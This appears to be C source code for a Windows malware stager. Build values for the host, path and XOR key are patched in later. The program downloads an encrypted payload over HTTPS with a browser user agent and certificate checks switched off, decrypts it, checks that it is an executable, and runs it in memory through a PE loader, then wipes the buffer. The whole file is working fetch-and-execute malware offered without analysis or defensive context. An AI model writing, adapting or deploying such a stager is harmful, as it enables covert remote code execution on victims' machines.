#include <windows.h>
#include <winhttp.h>
#include <string.h>
#include <stdlib.h>
#include "pe_loader.h"

#pragma comment(lib, "winhttp")

// Per-stager XOR key (32 bytes) — patched at build time by build_stager.py
static const unsigned char STAGE_KEY[32] = {
    0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
};

// Staging URL components — patched at build time
static const wchar_t STAGE_HOST[] = L"PLACEHOLDER_HOST_PLACEHOLDER_HOST";
static const wchar_t STAGE_PATH[] = L"/api/payloads/PLACEHOLDER_ID_PLACEHOLDER/stage";
static const INTERNET_PORT STAGE_PORT = 443;

static void xor_decrypt(unsigned char *data, size_t len,
                         const unsigned char *key, size_t key_len) {
    for (size_t i = 0; i < len; i++)
        data[i] ^= key[i % key_len];
}

static unsigned char *download_payload(size_t *out_len) {
    *out_len = 0;

    HINTERNET session = WinHttpOpen(
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) return NULL;

    HINTERNET connect = WinHttpConnect(session, STAGE_HOST, STAGE_PORT, 0);
    if (!connect) { WinHttpCloseHandle(session); return NULL; }

    HINTERNET request = WinHttpOpenRequest(connect, L"GET", STAGE_PATH,
        NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
        WINHTTP_FLAG_SECURE);
    if (!request) {
        WinHttpCloseHandle(connect);
        WinHttpCloseHandle(session);
        return NULL;
    }

    // Accept self-signed certs
    DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                  SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE |
                  SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
    WinHttpSetOption(request, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));

    if (!WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0) ||
        !WinHttpReceiveResponse(request, NULL)) {
        WinHttpCloseHandle(request);
        WinHttpCloseHandle(connect);
        WinHttpCloseHandle(session);
        return NULL;
    }

    // Read into growing buffer
    unsigned char *buf = NULL;
    size_t total = 0;
    DWORD avail, nread;
    while (WinHttpQueryDataAvailable(request, &avail) && avail > 0) {
        unsigned char *tmp = (unsigned char *)realloc(buf, total + avail);
        if (!tmp) { free(buf); buf = NULL; total = 0; break; }
        buf = tmp;
        if (!WinHttpReadData(request, buf + total, avail, &nread)) break;
        total += nread;
    }

    WinHttpCloseHandle(request);
    WinHttpCloseHandle(connect);
    WinHttpCloseHandle(session);

    *out_len = total;
    return buf;
}

int WINAPI WinMain(HINSTANCE h, HINSTANCE hp, LPSTR cmd, int show) {
    (void)h; (void)hp; (void)cmd; (void)show;

    size_t payload_len;
    unsigned char *payload = download_payload(&payload_len);
    if (!payload || payload_len < 1024)
        return 1;

    // Decrypt
    xor_decrypt(payload, payload_len, STAGE_KEY, sizeof(STAGE_KEY));

    // Verify MZ
    if (payload[0] != 'M' || payload[1] != 'Z') {
        memset(payload, 0, payload_len);
        free(payload);
        return 1;
    }

    // Load and execute
    int result = pe_load_and_execute(payload, payload_len);

    memset(payload, 0, payload_len);
    free(payload);

    return result;
}
